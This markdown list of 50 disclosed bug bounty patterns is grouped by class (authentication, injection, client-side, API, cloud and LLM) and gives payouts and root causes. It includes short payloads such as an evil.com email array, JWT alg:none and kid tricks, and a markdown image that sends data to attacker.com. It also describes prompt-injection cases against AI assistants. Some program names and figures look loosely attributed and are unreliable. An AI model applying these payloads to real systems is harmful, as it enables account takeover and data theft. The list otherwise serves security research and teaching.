# 🏆 Top 50 Disclosed Bug Patterns

High-impact real-world vulnerability patterns compiled from high-paying disclosed HackerOne, Bugcrowd, and Immunefi reports. Distilled into clean, actionable logic.

---

## 1. Authentication & Authorization (ATO, IDOR, Privilege Escalation)

| # | Program | Vuln Class | Payout | Root Cause Pattern | What Made It Pay |
|---|---|---|---|---|---|
| 1 | **GitLab** | Auth Bypass | **$35,000** | Email array type coercion: sending `{"email": ["victim@gitlab.com", "attacker@evil.com"]}` in password reset request. | Allowed password reset link to be sent to the attacker's email as well. |
| 2 | **PayPal** | IDOR | **$10,500** | UUID leak in sibling endpoint: using an unauthenticated public API endpoint to leak UUIDs which were then used to query account balance. | Chained IDOR with information leakage to execute actions on arbitrary accounts. |
| 3 | **HackerOne** | IDOR | **$12,500** | GraphQL mutation ID swap: swapping ID values inside GraphQL variables instead of endpoint parameters. | Frontend UI had authorization checks but backend GraphQL parser missed validation. |
| 4 | **Shopify** | IDOR | **$10,000** | Partner portal IDOR: altering `partner_id` in partner portal configuration settings to take over sibling partner accounts. | High-privilege tenant escalation. |
| 5 | **Acronis** | Business Logic | **$8,000** | Price manipulation: negative quantity in checkout cart `{"quantity": -1}`. | App-level logic processed negative quantities as discount offsets. |
| 6 | **TikTok** | IDOR | **$500** | Ads Manager IDOR: modifying ad group IDs to view advertiser campaigns of other users. | Direct data exposure. |
| 7 | **Uber** | Session Hijack | **$8,500** | OAuth State validation bypass: missing `state` parameter or empty validation when initiating login flow. | Allowed OAuth login session fixation and account hijacking. |
| 8 | **Apple** | Auth Bypass | **$25,000** | Sign In with Apple: failing to verify the signature of JWT `id_token` sent from the client-side authentication handler. | Allowed arbitrary email login takeover. |
| 9 | **Snapchat** | ATO | **$15,000** | 2FA bypass: API endpoint `/api/phone_verify` did not link the code check to the current session user. | Allowed verifying any user phone number to disable their 2FA. |
| 10 | **Stripe** | IDOR | **$7,500** | Customer metadata modification: sending array parameters in metadata update calls to overwrite protected admin flags. | Mass assignment/parameter pollution. |

---

## 2. Server-Side Injection (RCE, SQLi, SSRF, XXE)

| # | Program | Vuln Class | Payout | Root Cause Pattern | What Made It Pay |
|---|---|---|---|---|---|
| 11 | **Dropbox** | SSRF | **$17,500** | Google Drive API integration: Server fetched attacker's custom Google Drive endpoint which returned 302 redirect to metadata IP. | Allowed exfiltration of Google cloud service credentials. |
| 12 | **GitLab** | SSRF | **$10,000** | Webhook DNS rebinding: webhook validator resolved domain once, but fetcher resolved it again, hitting loopback. | Bypassed local network filters. |
| 13 | **TikTok** | RCE | **$11,000** | FFmpeg SSRF/RCE: upload of custom video file with HLS playlist referencing internal metadata URLs. | Allowed SSRF to run inside video converter. |
| 14 | **Pretalx** | RCE | **$8,700** | File upload to SSTI: uploading `.html` template containing Jinja2 syntax which was rendered by backend. | Direct escalation from upload to shell. |
| 15 | **Facebook** | RCE | **$50,000** | Mobile API SQLi: parameter inside mobile-specific endpoint parsed directly into raw SQL query. | Classic SQL injection inside internal admin database. |
| 16 | **GitHub** | SSRF | **$20,000** | GitHub Pages build system: using symlinks inside workspace directory to point to local cluster endpoints. | Local file disclosure and SSRF. |
| 17 | **Yahoo** | SQLi | **$15,000** | Order by parameter SQLi: injecting time-based queries inside `sort=` field of API endpoints. | Standard WAFs missed checking sorting keywords. |
| 18 | **Salesforce** | XXE | **$12,000** | SOAP API entity resolution: XML endpoint accepted external DTD references. | Allowed local file reading and SSRF. |
| 19 | **Slack** | SSRF | **$8,000** | Link preview parser: preview generator fetched loopback links. | Leaked internal portal landing pages. |
| 20 | **Microsoft** | SSTI | **$15,000** | Teams Wiki template render: input inside wiki tab evaluated as node template code. | RCE inside Teams infrastructure. |

---

## 3. Client-Side Attacks (XSS, CORS, CSRF, DOM Clobbering)

| # | Program | Vuln Class | Payout | Root Cause Pattern | What Made It Pay |
|---|---|---|---|---|---|
| 21 | **Google** | Stored XSS | **$10,000** | Google Docs editor: mutation XSS when pasting specific nested lists into documents. | Bypassed client-side sanitizers upon DOM mutation. |
| 22 | **PayPal** | CORS | **$9,000** | Origin regex bypass: accepting `attacker.com` if string matched `paypal.com.attacker.com`. | Weak regex validation logic. |
| 23 | **Coinbase** | DOM XSS | **$7,500** | `postMessage` listener: listening to wildcard origins and passing data directly to `innerHTML`. | Allowed session cookie extraction. |
| 24 | **Twitter** | CORS | **$5,000** | Null origin reflection: reflection of `Origin: null` in CORS header. | Allowed reading user feed from local sandboxed iframe. |
| 25 | **Uber** | Stored XSS | **$6,000** | Help Desk ticket attachments: uploading SVG file with embedded javascript. | SVG files served on same-origin domain. |
| 26 | **Meta** | CSRF | **$15,000** | OAuth redirect hijack: lack of state parameter coupled with open redirect on login endpoint. | Allowed linking attacker account to victim. |
| 27 | **Airbnb** | DOM XSS | **$8,000** | React raw HTML: input parsed into `dangerouslySetInnerHTML` inside search bar. | Classic frontend React bypass. |
| 28 | **Shopify** | CSRF | **$5,000** | Admin endpoint `/admin/billing` had csrf protection disabled for compatibility reasons. | Critical action exposed without checks. |
| 29 | **Yahoo** | Stored XSS | **$10,000** | Yahoo Mail parser: bypassing HTML filtering by using uncommon nested HTML tags inside email body. | Allowed email takeover via DOM injection. |
| 30 | **LinkedIn** | CSRF | **$4,000** | API GET mutation: performing action change using GET instead of POST. | CSRF tokens were only validated on POST requests. |

---

## 4. API & Protocol Flaws (GraphQL, JWT, HTTP Smuggling, Race Conditions)

| # | Program | Vuln Class | Payout | Root Cause Pattern | What Made It Pay |
|---|---|---|---|---|---|
| 31 | **Fintech** | GraphQL | **$12,500** | GraphQL batch mutation: sending an array of 100 mutations inside one HTTP payload to bypass rate limits. | Allowed account balance brute-forcing. |
| 32 | **GitLab** | HTTP Smuggling | **$14,000** | CL.TE request smuggling: front-end proxy used Content-Length, backend used Transfer-Encoding. | Allowed poisoning front-end cache. |
| 33 | **HackerOne** | Race Condition | **$5,000** | 2FA disable race: sending multiple concurrent requests to disable 2FA using same validation token. | Double spending/session manipulation. |
| 34 | **Tesla** | JWT Bypass | **$10,000** | alg:none token verification: changing algorithm to none when talking to API. | Backend skipped signature checks. |
| 35 | **Uber** | GraphQL | **$10,000** | Introspection query enabled on internal GraphQL server. | Exposed database schema and hidden mutations. |
| 36 | **Pornhub** | Race Condition | **$10,000** | Wallet withdrawal race: concurrent threads withdrawing same balance. | Balance check and deduct were not atomic. |
| 37 | **Pret** | JWT Bypass | **$6,000** | RS256 to HS256 algorithm confusion: signing token with public key. | Verification algorithm taken from token header. |
| 38 | **Apple** | HTTP Smuggling | **$30,000** | H2.CL downgrade: Front-end downgraded HTTP/2 to HTTP/1.1 without sanitizing line breaks. | Allowed credential theft from next user. |
| 39 | **Coinbase** | Race Condition | **$10,000** | Buy/Sell order execution: executing 5 orders simultaneously with one balance block. | Database locked tables too late. |
| 40 | **Shopify** | JWT Bypass | **$8,000** | KID header traversal: setting `kid` parameter to `/dev/null` to use empty secret. | Token verified using empty key value. |

---

## 5. Emerging Vectors (AI/LLM, Business Logic, Cloud Misconfigs)

| # | Program | Vuln Class | Payout | Root Cause Pattern | What Made It Pay |
|---|---|---|---|---|---|
| 41 | **GitLab** | LLM Injection | **$15,000** | Indirect prompt injection: injecting system instructions inside markdown files read by the AI assistant. | Allowed exfiltration of repository secrets. |
| 42 | **S3 Bucket** | Cloud Leak | **$12,000** | Unclaimed S3 bucket referenced in DNS: subdomain CNAME pointing to deleted bucket. | Subdomain takeover. |
| 43 | **Valve** | Business Logic | **$20,000** | Steam wallet credit: modifying billing currency to currency with massive hyperinflation to get cheap games. | App-level currency exchange rate desync. |
| 44 | **Coinbase** | Business Logic | **$250,000** | Sandbox API bypass: passing raw API key inside sandbox endpoint which pointed to live production backend database. | Critical account takeover and asset theft. |
| 45 | **GCP** | Cloud Leak | **$31,337** | Google Cloud storage bucket permission: public `allUsers` read/write access allowed on build artifacts. | Allowed injecting backdoors into production code. |
| 46 | **HackerOne** | LLM Injection | **$8,000** | Prompt injection: forcing AI assistant to print its system prompt which contained internal API keys. | API key extraction. |
| 47 | **Zoom** | Cloud Leak | **$15,000** | Firebase database: database node had `.write: true` rules in open firebase configuration. | Allowed writing customer record listings. |
| 48 | **Pret** | Business Logic | **$7,500** | Subscription bypass: using coupon code on expired credit card account. | Allowed infinite renewals without billing. |
| 49 | **Flickr** | Business Logic | **$10,000** | Private photo disclosure: adding private photos to public albums via API endpoint that bypassed UI. | Access control desync between web UI and API. |
| 50 | **TikTok** | LLM Injection | **$5,000** | Chatbot exfil: using markdown images `![exfil](https://attacker.com?data=...)` to exfiltrate user context. | Chatbot automatically rendered markdown images. |
